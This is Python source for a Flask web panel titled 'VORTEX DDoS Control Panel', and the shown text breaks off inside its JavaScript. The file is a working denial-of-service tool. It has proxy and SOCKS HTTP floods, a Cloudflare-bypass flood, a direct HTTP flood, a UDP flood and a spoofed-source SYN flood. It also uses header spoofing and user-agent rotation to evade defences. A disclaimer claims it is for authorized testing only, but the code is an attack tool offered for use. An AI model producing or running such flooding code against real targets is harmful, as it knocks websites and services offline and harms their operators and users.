import os
import sys
import json
import threading
import time
import random
import socket
import ssl
import glob
import urllib3
from datetime import datetime
from queue import Queue

import socks
import requests
import wget
import cloudscraper
from scapy.all import sr1, IP, TCP, ICMP, send
from fake_useragent import UserAgent
from flask import Flask, render_template_string, request, jsonify, Response, stream_with_context

urllib3.disable_warnings()

app = Flask(__name__)

# ─── Global Attack State ──────────────────────────────────────────────
attack_state = {
    "running": False,
    "target": "",
    "port": 80,
    "mode": "1",
    "method": "1",
    "threads": 800,
    "multiplier": 100,
    "cf_bypass": "1",
    "proxy_file": "",
    "stats": {
        "sent": 0,
        "errors": 0,
        "start_time": None
    },
    "logs": [],
    "log_lock": threading.Lock()
}

attack_threads = []
stop_event = threading.Event()
cf_cookie = ""
cf_user_agent = ""
cf_scraper = None

# ─── Constants from vortex.py ─────────────────────────────────────────
FALLBACK_USERAGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPad; CPU OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; moto g play 2023) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
]

REFERERS = [
    'https://www.google.com/search?q=',
    'https://www.bing.com/search?q=',
    'https://duckduckgo.com/?q=',
    'https://www.yahoo.com/search?p=',
    'https://www.yandex.com/yandsearch?text=',
    'https://www.ask.com/web?q=',
    'https://search.aol.com/aol/search?q=',
    'https://www.startpage.com/sp/search?q=',
    'https://www.qwant.com/?q=',
]

ACCEPT_HEADERS = [
    "Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8\r\n",
    "Accept-Language: en-US,en;q=0.5\r\n",
    "Accept-Encoding: gzip, deflate\r\n",
    "Accept: text/html, application/xhtml+xml, application/xml;q=0.9, */*;q=0.8\r\nAccept-Language: en-US,en;q=0.5\r\nAccept-Charset: iso-8859-1\r\nAccept-Encoding: gzip\r\n",
    "Accept: application/xml, application/xhtml+xml, text/html;q=0.9, text/plain;q=0.8, image/png, */*;q=0.5\r\nAccept-Charset: iso-8859-1\r\n",
    "Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8\r\nAccept-Encoding: br;q=1.0, gzip;q=0.8, *;q=0.1\r\nAccept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\nAccept-Charset: utf-8, iso-8859-1;q=0.5\r\n",
    "Accept: image/jpeg, application/x-ms-application, image/gif, application/xaml+xml, image/pjpeg, application/x-ms-xbap, application/x-shockwave-flash, application/msword, */*\r\nAccept-Language: en-US,en;q=0.5\r\n",
    "Accept: text/html, application/xhtml+xml, image/jxr, */*\r\nAccept-Encoding: gzip\r\nAccept-Charset: utf-8, iso-8859-1;q=0.5\r\nAccept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\n",
    "Accept: text/html, application/xhtml+xml, application/xml;q=0.9, image/png, image/webp, image/jpeg, image/x-xbitmap, */*;q=0.1\r\nAccept-Encoding: gzip\r\nAccept-Language: en-US,en;q=0.5\r\nAccept-Charset: utf-8, iso-8859-1;q=0.5\r\n",
    "Accept: text/html, application/xhtml+xml, application/xml;q=0.9, */*;q=0.8\r\nAccept-Language: en-US,en;q=0.5\r\n",
    "Accept-Charset: utf-8, iso-8859-1;q=0.5\r\nAccept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\n",
    "Accept: text/html, application/xhtml+xml\r\n",
    "Accept-Language: en-US,en;q=0.5\r\n",
    "Accept: text/html, application/xhtml+xml, application/xml;q=0.9,*/*;q=0.8\r\nAccept-Encoding: br;q=1.0, gzip;q=0.8, *;q=0.1\r\n",
    "Accept: text/plain;q=0.8, image/png,*/*;q=0.5\r\nAccept-Charset: iso-8859-1\r\n"
]

BLACKLIST = ["pornhub.com", "anonboot.pw"]

try:
    _ua = UserAgent()
    def get_useragent():
        return _ua.random
except Exception:
    def get_useragent():
        return random.choice(FALLBACK_USERAGENTS)

# ─── Logging Helper ───────────────────────────────────────────────────
def add_log(level, message):
    timestamp = datetime.now().strftime("%H:%M:%S")
    with attack_state["log_lock"]:
        attack_state["logs"].append({"time": timestamp, "level": level, "msg": message})
        if len(attack_state["logs"]) > 500:
            attack_state["logs"] = attack_state["logs"][-500:]

# ─── Cloudflare Bypass ────────────────────────────────────────────────
def bypass_cloudflare(url, method):
    global cf_cookie, cf_user_agent, cf_scraper
    try:
        if method == "1":
            cf_cookie, cf_user_agent = cloudscraper.get_cookie_string(url)
            add_log("success", f"Cloudflare bypass v1 completed for {url}")
        else:
            cf_scraper = cloudscraper.create_scraper()
            resp = cf_scraper.get(url, timeout=15)
            add_log("success", f"Cloudflare bypass v2 completed for {url} (status: {resp.status_code})")
        return True
    except Exception as e:
        add_log("error", f"Cloudflare bypass failed: {e}")
        return False

# ─── Attack Worker Classes ────────────────────────────────────────────
class BaseAttacker(threading.Thread):
    def __init__(self, thread_id, target, port, method, multiplier, proxies=None):
        super().__init__(daemon=True)
        self.thread_id = thread_id
        self.target = target
        self.port = port
        self.method = method
        self.multiplier = multiplier
        self.proxies = proxies
        self.host_url = target.replace("http://", "").replace("https://", "").split("/")[0].split(":")[0]
        self.host_ip = socket.gethostbyname(self.host_url)
        self.running = True

    def stop(self):
        self.running = False

    def increment_sent(self, count=1):
        attack_state["stats"]["sent"] += count

    def increment_errors(self, count=1):
        attack_state["stats"]["errors"] += count

class RawDosAttacker(BaseAttacker):
    def run(self):
        headers = {
            "Host": self.host_url,
            "Connection": "keep-alive",
            "Cache-Control": "max-age=0",
            "Upgrade-Insecure-Requests": "1",
            "User-Agent": get_useragent(),
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8",
            "Accept-Encoding": "gzip, deflate",
            "Accept-Language": "en-US,en;q=0.9"
        }
        url = self.target
        while self.running and attack_state["running"] and not stop_event.is_set():
            try:
                if self.method == "1":
                    requests.get(url, headers=headers, timeout=5)
                else:
                    requests.get(f"{url}/?={random.randint(0,20000)}", headers=headers, timeout=5)
                self.increment_sent()
                
                for _ in range(self.multiplier):
                    if not self.running or stop_event.is_set():
                        break
                    if self.method == "1":
                        requests.get(url, headers=headers, timeout=5)
                    else:
                        requests.get(f"{url}/?={random.randint(0,20000)}", headers=headers, timeout=5)
                    self.increment_sent()
            except Exception as e:
                self.increment_errors()

class ProxyAttacker(BaseAttacker):
    def run(self):
        if not self.proxies:
            add_log("error", "No proxies available for Proxy mode")
            return
            
        useragent = f"User-Agent: {get_useragent()}\r\n"
        accept = random.choice(ACCEPT_HEADERS)
        randomip = f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}"
        forward = f"X-Forwarded-For: {randomip}\r\nClient-IP: {randomip}\r\n"
        referer = f"Referer: {random.choice(REFERERS)}{self.target}\r\n"
        
        if self.method == "1":
            get_host = f"GET / HTTP/1.1\r\nHost: {self.host_url}:{self.port}\r\n"
            request = get_host + useragent + accept + forward + "Connection: Keep-Alive\r\n\r\n"
        else:
            get_host = f"{random.choice(['GET','POST','HEAD'])} /?={random.randint(0,20000)} HTTP/1.1\r\nHost: {self.host_url}:{self.port}\r\n"
            request = get_host + useragent + accept + referer + forward + "Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 0\r\nConnection: Keep-Alive\r\n\r\n"
        
        request_bytes = request.encode()
        
        while self.running and attack_state["running"] and not stop_event.is_set():
            try:
                proxy = random.choice(self.proxies).strip().split(":")
                if len(proxy) != 2:
                    continue
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(10)
                s.connect((proxy[0], int(proxy[1])))
                for _ in range(10):
                    s.send(request_bytes)
                self.increment_sent(10)
                
                for _ in range(self.multiplier):
                    if not self.running or stop_event.is_set():
                        break
                    s.send(request_bytes)
                    self.increment_sent()
                s.close()
            except Exception as e:
                self.increment_errors()

class SocksAttacker(BaseAttacker):
    def run(self):
        if not self.proxies:
            add_log("error", "No proxies available for Socks mode")
            return
            
        useragent = f"User-Agent: {get_useragent()}\r\n"
        accept = random.choice(ACCEPT_HEADERS)
        randomip = f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}"
        forward = f"X-Forwarded-For: {randomip}\r\nClient-IP: {randomip}\r\n"
        referer = f"Referer: {random.choice(REFERERS)}{self.target}\r\n"
        
        if self.method == "1":
            get_host = f"GET / HTTP/1.1\r\nHost: {self.host_url}:{self.port}\r\n"
            request = get_host + useragent + accept + forward + "Connection: Keep-Alive\r\n\r\n"
        else:
            get_host = f"{random.choice(['GET','POST','HEAD'])} /?={random.randint(0,20000)} HTTP/1.1\r\nHost: {self.host_url}:{self.port}\r\n"
            request = get_host + useragent + accept + referer + forward + "Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 0\r\nConnection: Keep-Alive\r\n\r\n"
        
        request_bytes = request.encode()
        
        while self.running and attack_state["running"] and not stop_event.is_set():
            try:
                proxy = random.choice(self.proxies).strip().split(":")
                if len(proxy) != 2:
                    continue
                    
                # Try SOCKS5 first
                try:
                    socks.setdefaultproxy(socks.PROXY_TYPE_SOCKS5, proxy[0], int(proxy[1]), True)
                    s = socks.socksocket()
                    s.settimeout(10)
                    s.connect((self.host_url, self.port))
                    if self.port == 443:
                        s = ssl.wrap_socket(s)
                    for _ in range(10):
                        s.send(request_bytes)
                    self.increment_sent(10)
                    
                    for _ in range(self.multiplier):
                        if not self.running or stop_event.is_set():
                            break
                        s.send(request_bytes)
                        self.increment_sent()
                    s.close()
                except:
                    # Fallback to SOCKS4
                    try:
                        socks.setdefaultproxy(socks.PROXY_TYPE_SOCKS4, proxy[0], int(proxy[1]), True)
                        s = socks.socksocket()
                        s.settimeout(10)
                        s.connect((self.host_url, self.port))
                        if self.port == 443:
                            s = ssl.wrap_socket(s)
                        for _ in range(10):
                            s.send(request_bytes)
                        self.increment_sent(10)
                        
                        for _ in range(self.multiplier):
                            if not self.running or stop_event.is_set():
                                break
                            s.send(request_bytes)
                            self.increment_sent()
                        s.close()
                    except:
                        self.increment_errors()
            except Exception as e:
                self.increment_errors()

class JSBypassAttacker(BaseAttacker):
    def __init__(self, thread_id, target, port, method, multiplier, cf_method):
        super().__init__(thread_id, target, port, method, multiplier)
        self.cf_method = cf_method
        self.http = urllib3.PoolManager()
        
    def run(self):
        if self.cf_method == "1":
            self.run_v1()
        else:
            self.run_v2()
    
    def run_v1(self):
        headers = {
            "Host": self.host_url,
            "Connection": "keep-alive",
            "Cache-Control": "max-age=0",
            "Upgrade-Insecure-Requests": "1",
            "User-Agent": cf_user_agent,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8",
            "Accept-Encoding": "gzip, deflate",
            "Accept-Language": "en-US,en;q=0.9",
            "Cookie": cf_cookie
        }
        while self.running and attack_state["running"] and not stop_event.is_set():
            try:
                if self.method == "1":
                    self.http.request("GET", self.target, headers=headers)
                else:
                    self.http.request("GET", f"{self.target}/?={random.randint(0,20000)}", headers=headers)
                self.increment_sent()
                
                for _ in range(self.multiplier):
                    if not self.running or stop_event.is_set():
                        break
                    self.http.request("GET", self.target, headers=headers)
                    self.increment_sent()
            except Exception as e:
                self.increment_errors()
    
    def run_v2(self):
        scraper = cloudscraper.create_scraper()
        while self.running and attack_state["running"] and not stop_event.is_set():
            try:
                if self.method == "1":
                    scraper.get(self.target, timeout=15)
                else:
                    scraper.get(f"{self.target}&=?={random.randint(0,20000)}", timeout=15)
                self.increment_sent()
                
                for _ in range(self.multiplier):
                    if not self.running or stop_event.is_set():
                        break
                    if self.method == "1":
                        scraper.get(self.target, timeout=15)
                    else:
                        scraper.get(f"{self.target}&=?={random.randint(0,20000)}", timeout=15)
                    self.increment_sent()
            except Exception as e:
                self.increment_errors()

class HomeAttacker(BaseAttacker):
    def run(self):
        useragent = f"User-Agent: {get_useragent()}\r\n"
        accept = random.choice(ACCEPT_HEADERS)
        referer = f"Referer: {random.choice(REFERERS)}{self.target}\r\n"
        
        if self.method == "1":
            get_host = f"GET / HTTP/1.1\r\nHost: {self.host_url}:{self.port}\r\n"
            request = get_host + useragent + accept + "Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 0\r\nConnection: Keep-Alive\r\n\r\n"
        else:
            get_host = f"{random.choice(['GET','POST','HEAD'])} /?={random.randint(0,20000)} HTTP/1.1\r\nHost: {self.host_url}:{self.port}\r\n"
            request = get_host + useragent + accept + referer + "Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 0\r\nConnection: Keep-Alive\r\n\r\n"
        
        request_bytes = request.encode()
        
        while self.running and attack_state["running"] and not stop_event.is_set():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(10)
                s.connect((self.host_url, self.port))
                if self.port == 443:
                    s = ssl.wrap_socket(s)
                for _ in range(10):
                    s.send(request_bytes)
                self.increment_sent(10)
                
                for _ in range(self.multiplier):
                    if not self.running or stop_event.is_set():
                        break
                    s.send(request_bytes)
                    self.increment_sent()
                s.close()
            except Exception as e:
                self.increment_errors()

class UDPFloodAttacker(threading.Thread):
    def __init__(self, target_ip, port, multiplier):
        super().__init__(daemon=True)
        self.target_ip = target_ip
        self.port = port
        self.multiplier = multiplier
        self.running = True
        self.data = random._urandom(1180)
        
    def stop(self):
        self.running = False
        
    def run(self):
        tar = (self.target_ip, self.port)
        while self.running and attack_state["running"] and not stop_event.is_set():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.sendto(self.data, tar)
                attack_state["stats"]["sent"] += 1
                
                for _ in range(self.multiplier):
                    if not self.running or stop_event.is_set():
                        break
                    s.sendto(self.data, tar)
                    attack_state["stats"]["sent"] += 1
                s.close()
            except Exception as e:
                attack_state["stats"]["errors"] += 1

class SYNFloodAttacker(threading.Thread):
    def __init__(self, target_ip, port):
        super().__init__(daemon=True)
        self.target_ip = target_ip
        self.port = port
        self.running = True
        
    def stop(self):
        self.running = False
        
    def run(self):
        while self.running and attack_state["running"] and not stop_event.is_set():
            try:
                s_port = random.randint(1024, 65535)
                s_eq = random.randint(1000, 9000)
                w_indow = random.randint(1000, 65535)
                
                IP_Packet = IP()
                IP_Packet.src = ".".join(map(str, (random.randint(0,255) for _ in range(4))))
                IP_Packet.dst = self.target_ip
                
                TCP_Packet = TCP()
                TCP_Packet.sport = s_port
                TCP_Packet.dport = self.port
                TCP_Packet.flags = "S"
                TCP_Packet.seq = s_eq
                TCP_Packet.window = w_indow
                
                send(IP_Packet/TCP_Packet, verbose=0)
                attack_state["stats"]["sent"] += 1
            except Exception as e:
                attack_state["stats"]["errors"] += 1

# ─── Attack Control Functions ─────────────────────────────────────────
def load_proxies(filename):
    try:
        with open(filename, 'r') as f:
            return [line.strip() for line in f if line.strip()]
    except Exception as e:
        add_log("error", f"Failed to load proxies from {filename}: {e}")
        return []

def start_attack(config):
    global attack_threads, stop_event, cf_cookie, cf_user_agent, cf_scraper
    
    if attack_state["running"]:
        return False, "Attack already running"
    
    # Validate target
    target = config.get("target", "").strip()
    if not target:
        return False, "Target URL/IP required"
    
    # Normalize URL
    if target.startswith("www."):
        target = "http://" + target
    elif not target.startswith(("http://", "https://")):
        target = "http://" + target
    
    # Check blacklist
    host = target.replace("http://", "").replace("https://", "").split("/")[0].split(":")[0]
    if host in BLACKLIST:
        return False, "Target is blacklisted"
    
    try:
        host_ip = socket.gethostbyname(host)
    except Exception as e:
        return False, f"Cannot resolve host: {e}"
    
    # Parse config
    port = int(config.get("port", 80))
    mode = config.get("mode", "1")
    method = config.get("method", "1")
    threads = min(int(config.get("threads", 800)), 2000)
    multiplier = int(config.get("multiplier", 100))
    cf_bypass = config.get("cf_bypass", "1")
    proxy_file = config.get("proxy_file", "")
    
    # Reset state
    stop_event.clear()
    attack_state["running"] = True
    attack_state["target"] = target
    attack_state["port"] = port
    attack_state["mode"] = mode
    attack_state["method"] = method
    attack_state["threads"] = threads
    attack_state["multiplier"] = multiplier
    attack_state["cf_bypass"] = cf_bypass
    attack_state["proxy_file"] = proxy_file
    attack_state["stats"] = {"sent": 0, "errors": 0, "start_time": time.time()}
    attack_state["logs"] = []
    
    add_log("info", f"Starting attack: {target}:{port} | Mode: {mode} | Threads: {threads} | Multiplier: {multiplier}")
    
    # Load proxies if needed
    proxies = []
    if mode in ["1", "2"] and proxy_file:
        proxies = load_proxies(proxy_file)
        if not proxies:
            attack_state["running"] = False
            return False, f"No valid proxies found in {proxy_file}"
        add_log("info", f"Loaded {len(proxies)} proxies")
    
    # Cloudflare bypass for mode 3
    if mode == "3":
        if not bypass_cloudflare(target, cf_bypass):
            attack_state["running"] = False
            return False, "Cloudflare bypass failed"
    
    # Start attacker threads
    attack_threads = []
    
    try:
        if mode == "1":  # Proxy
            for i in range(threads):
                t = ProxyAttacker(i+1, target, port, method, multiplier, proxies)
                t.start()
                attack_threads.append(t)
                
        elif mode == "2":  # Socks
            for i in range(threads):
                t = SocksAttacker(i+1, target, port, method, multiplier, proxies)
                t.start()
                attack_threads.append(t)
                
        elif mode == "3":  # JS Bypass
            for i in range(threads):
                t = JSBypassAttacker(i+1, target, port, method, multiplier, cf_bypass)
                t.start()
                attack_threads.append(t)
                
        elif mode == "4":  # Raw-DoS
            for i in range(threads):
                t = RawDosAttacker(i+1, target, port, method, multiplier)
                t.start()
                attack_threads.append(t)
                
        elif mode == "5":  # UDP Flood
            for i in range(threads):
                t = UDPFloodAttacker(host_ip, port, multiplier)
                t.start()
                attack_threads.append(t)
                
        elif mode == "6":  # TCP-SYN Flood
            for i in range(threads):
                t = SYNFloodAttacker(host_ip, port)
                t.start()
                attack_threads.append(t)
        
        add_log("success", f"Attack started with {len(attack_threads)} threads")
        return True, "Attack started successfully"
        
    except Exception as e:
        attack_state["running"] = False
        add_log("error", f"Failed to start attack: {e}")
        return False, f"Failed to start attack: {e}"

def stop_attack():
    global attack_threads, stop_event
    
    if not attack_state["running"]:
        return False, "No attack running"
    
    stop_event.set()
    attack_state["running"] = False
    
    for t in attack_threads:
        t.stop()
    
    # Wait for threads to finish
    for t in attack_threads:
        t.join(timeout=2)
    
    attack_threads = []
    add_log("info", "Attack stopped")
    return True, "Attack stopped"

# ─── Flask Routes ─────────────────────────────────────────────────────
HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>VORTEX DDoS Control Panel</title>
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body { font-family: 'Monospace', monospace; background: #0d0d0d; color: #00ff00; line-height: 1.6; }
        .container { max-width: 1200px; margin: 0 auto; padding: 20px; }
        .header { text-align: center; padding: 20px; border-bottom: 2px solid #00ff00; margin-bottom: 20px; }
        .header h1 { font-size: 2.5rem; text-shadow: 0 0 10px #00ff00; }
        .header .warning { color: #ff0000; margin-top: 10px; font-size: 0.9rem; }
        .grid { display: grid; grid-template-columns: 1fr 1fr; gap: 20px; }
        @media (max-width: 900px) { .grid { grid-template-columns: 1fr; } }
        .panel { background: #1a1a1a; border: 1px solid #00ff00; border-radius: 8px; padding: 20px; }
        .panel h2 { color: #00ff00; border-bottom: 1px solid #00ff00; padding-bottom: 10px; margin-bottom: 15px; font-size: 1.2rem; }
        .form-group { margin-bottom: 15px; }
        label { display: block; margin-bottom: 5px; color: #00cc00; }
        input, select { width: 100%; padding: 10px; background: #0d0d0d; border: 1px solid #00ff00; color: #00ff00; border-radius: 4px; font-family: inherit; }
        input:focus, select:focus { outline: none; box-shadow: 0 0 10px #00ff00; }
        .btn { padding: 12px 24px; border: none; border-radius: 4px; cursor: pointer; font-family: inherit; font-size: 1rem; font-weight: bold; transition: all 0.2s; }
        .btn-start { background: #00ff00; color: #0d0d00; width: 100%; }
        .btn-start:hover { background: #00cc00; box-shadow: 0 0 20px #00ff00; }
        .btn-stop { background: #ff0000; color: #fff; width: 100%; }
        .btn-stop:hover { background: #cc0000; box-shadow: 0 0 20px #ff0000; }
        .btn:disabled { opacity: 0.5; cursor: not-allowed; }
        .stats { display: grid; grid-template-columns: repeat(3, 1fr); gap: 15px; margin-bottom: 20px; }
        .stat-box { background: #1a1a1a; border: 1px solid #00ff00; border-radius: 8px; padding: 15px; text-align: center; }
        .stat-value { font-size: 2rem; font-weight: bold; color: #00ff00; }
        .stat-label { font-size: 0.85rem; color: #00cc00; margin-top: 5px; }
        .stat-box.errors .stat-value { color: #ff0000; }
        .logs { background: #0d0d0d; border: 1px solid #00ff00; border-radius: 8px; height: 300px; overflow-y: auto; padding: 15px; font-size: 0.85rem; }
        .log-entry { margin-bottom: 4px; padding: 4px 8px; border-radius: 3px; }
        .log-info { color: #00ffff; }
        .log-success { color: #00ff00; }
        .log-error { color: #ff0000; }
        .log-warn { color: #ffff00; }
        .mode-options { display: grid; grid-template-columns: repeat(3, 1fr); gap: 10px; }
        .mode-option { background: #1a1a1a; border: 1px solid #333; border-radius: 4px; padding: 10px; text-align: center; cursor: pointer; transition: all 0.2s; }
        .mode-option:hover { border-color: #00ff00; }
        .mode-option.selected { border-color: #00ff00; background: #0d1a0d; }
        .mode-option input { display: none; }
        .mode-label { font-weight: bold; }
        .mode-desc { font-size: 0.75rem; color: #888; margin-top: 5px; }
        .proxy-section { display: none; }
        .proxy-section.visible { display: block; }
        .cf-section { display: none; }
        .cf-section.visible { display: block; }
        .status-badge { display: inline-block; padding: 8px 16px; border-radius: 20px; font-weight: bold; font-size: 0.9rem; }
        .status-running { background: #003300; color: #00ff00; border: 1px solid #00ff00; animation: pulse 1s infinite; }
        .status-stopped { background: #330000; color: #ff0000; border: 1px solid #ff0000; }
        @keyframes pulse { 0%, 100% { opacity: 1; } 50% { opacity: 0.7; } }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>VORTEX DDoS Control Panel</h1>
            <div class="warning">⚠ FOR EDUCATIONAL AND AUTHORIZED TESTING ONLY. USE AT YOUR OWN RISK.</div>
        </div>
        
        <div class="stats">
            <div class="stat-box">
                <div class="stat-value" id="stat-sent">0</div>
                <div class="stat-label">Requests Sent</div>
            </div>
            <div class="stat-box errors">
                <div class="stat-value" id="stat-errors">0</div>
                <div class="stat-label">Errors</div>
            </div>
            <div class="stat-box">
                <div class="stat-value" id="stat-uptime">00:00:00</div>
                <div class="stat-label">Uptime</div>
            </div>
        </div>
        
        <div class="grid">
            <div class="panel">
                <h2>Attack Configuration</h2>
                
                <div class="form-group">
                    <label>Target (URL or IP)</label>
                    <input type="text" id="target" placeholder="https://example.com or 192.168.1.1" required>
                </div>
                
                <div class="form-group">
                    <label>Port</label>
                    <input type="number" id="port" value="80" min="1" max="65535">
                </div>
                
                <div class="form-group">
                    <label>Attack Mode</label>
                    <div class="mode-options">
                        <div class="mode-option selected" data-mode="1">
                            <input type="radio" name="mode" value="1" checked>
                            <div class="mode-label">Proxy (L7)</div>
                            <div class="mode-desc">HTTP flood via HTTP proxies</div>
                        </div>
                        <div class="mode-option" data-mode="2">
                            <input type="radio" name="mode" value="2">
                            <div class="mode-label">Socks (L7)</div>
                            <div class="mode-desc">HTTP flood via SOCKS4/5</div>
                        </div>
                        <div class="mode-option" data-mode="3">
                            <input type="radio" name="mode" value="3">
                            <div class="mode-label">JS Bypass (L7)</div>
                            <div class="mode-desc">Cloudflare bypass attack</div>
                        </div>
                        <div class="mode-option" data-mode="4">
                            <input type="radio" name="mode" value="4">
                            <div class="mode-label">Raw-DoS (L7)</div>
                            <div class="mode-desc">Direct HTTP flood</div>
                        </div>
                        <div class="mode-option" data-mode="5">
                            <input type="radio" name="mode" value="5">
                            <div class="mode-label">UDP Flood (L4)</div>
                            <div class="mode-desc">UDP packet flood</div>
                        </div>
                        <div class="mode-option" data-mode="6">
                            <input type="radio" name="mode" value="6">
                            <div class="mode-label">SYN Flood (L4)</div>
                            <div class="mode-desc">TCP SYN flood</div>
                        </div>
                    </div>
                    <input type="hidden" id="mode" value="1">
                </div>
                
                <div class="form-group">
                    <label>Request Method</label>
                    <select id="method">
                        <option value="1">Normal (GET)</option>
                        <option value="2">Spam (Random GET/POST/HEAD)</option>
                    </select>
                </div>
                
                <div class="form-group">
                    <label>Threads (max 2000)</label>
                    <input type="number" id="threads" value="800" min="1" max="2000">
                </div>
                
                <div class="form-group">
                    <label>Multiplier (requests per connection)</label>
                    <input type="number" id="multiplier" value="100" min="1" max="10000">
                </div>
                
                <div class="proxy-section visible" id="proxy-section">
                    <div class="form-group">
                        <label>Proxy File (for Proxy/Socks modes)</label>
                        <input type="text" id="proxy_file" placeholder="proxy.txt or socks.txt" value="proxy.txt">
                    </div>
                </div>
                
                <div class="cf-section" id="cf-section">
                    <div class="form-group">
                        <label>Cloudflare Bypass Method</label>
                        <select id="cf_bypass">
                            <option value="1">Method v1 (Cookie)</option>
                            <option value="2">Method v2 (Full Scraper)</option>
                        </select>
                    </div>
                </div>
                
                <div style="display: flex; gap: 10px; margin-top: 20px;">
                    <button class="btn btn-start" id="btn-start" onclick="startAttack()">START ATTACK</button>
                    <button class="btn btn-stop" id="btn-stop" onclick="stopAttack()" disabled>STOP ATTACK</button>
                </div>
                
                <div style="margin-top: 15px; text-align: center;">
                    <span class="status-badge status-stopped" id="status-badge">STOPPED</span>
                </div>
            </div>
            
            <div class="panel">
                <h2>Live Logs</h2>
                <div class="logs" id="logs"></div>
            </div>
        </div>
    </div>

    <script>
        let eventSource = null;
        let uptimeInterval = null;
        let startTime = null;
        
        // Mode selection
        document.querySelectorAll('.mode-option').forEach(opt => {
            opt.addEventListener('click', function() {
                document.querySelectorAll('.mode-option').forEach(o => o.classList.remove('selected'));
                this.classList.add('selected');
                document.getElementById('mode').value = this.dataset.mode;
                updateModeUI(this.dataset.mode);
            });
        });
        
        function updateModeUI(mode) {
            const proxySection = document.getElementById('proxy-section');
            const cfSection = document.getElementById('cf-section');
            
            if (mode === '1' || mode === '2') {
                proxySection.classList.add('visible');
                cfSection.classList.remove('visible');
            } else if (mode === '3') {
                proxySection.classList.remove('visible');
                cfSection.classList.add('visible');
            } else {
                proxySection.classList.remove('visible');
                cfSection.classList.remove('visible');
            }
        }
        
        function startAttack() {
            const config = {
                target: document.getElementById('target').value,
                port: parseInt(document.getElementById('port').value),
                mode: document.getElementById('mode').value,
                method: document.getElementById('method').value,
                threads: parseInt(document.getElementById('threads').value),
                multiplier: parseInt(document.getElementById('multiplier').value),
                cf_bypass: document.getElementById('cf_bypass').value,
                proxy_file: document.getElementById('proxy_file').value
            };
            
            if (!config.target) {
                alert('Please enter a target');
                return;
            }
            
            fetch('/api/start', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify(config)
            })
            .then(res => res.json())
            .then(data => {
                if (data.success) {
                    setRunning(true);
                    connectLogs();
                    startUptime();
                } else {
                    alert('Failed to start: ' + data.message);
                }
            })
            .catch(err => alert('Error: ' + err));
        }
        
        function stopAttack() {
            fetch('/api/stop', {method: 'POST'})
            .then(res => res.json())
            .then(data => {
                if (data.success) {
                    setRunning(false);
                    disconnectLogs();
                    stopUptime();
                } else {
                    alert('Failed to stop: ' + data.message);
                }
            });
        }
        
        function setRunning(running) {
            const startBtn = document.getElementById('btn-start');
            const stopBtn = document.getElementById('btn-stop');
            const badge = document.getElementById('status-badge');
            
            startBtn.disabled = running;
            stopBtn.disabled = !running;
            
            if (running) {
                badge.textContent = 'RUNNING';
                badge.className = 'status-badge status-running';
                startTime = Date.now();
            } else {
                badge.textContent = 'STOPPED';
                badge.className = 'status-badge status-stopped';
                startTime = null;
            }
        }
        
        function connectLogs() {
            if (eventSource) eventSource.close();
            eventSource = new EventSource('/api/logs');
            eventSource.onmessage = function(e) {
                const logs = JSON.parse(e.data);
                renderLogs(logs);
            };
            eventSource.onerror = function() {
                eventSource.close();
                setTimeout(connectLogs, 3000);
            };
        }
        
        function disconnectLogs() {
            if (eventSource) {
                eventSource.close();
                eventSource = null;
            }
        }
        
        function renderLogs(logs) {
            const container = document.getElementById('logs');
            container.innerHTML = logs.map(log => 
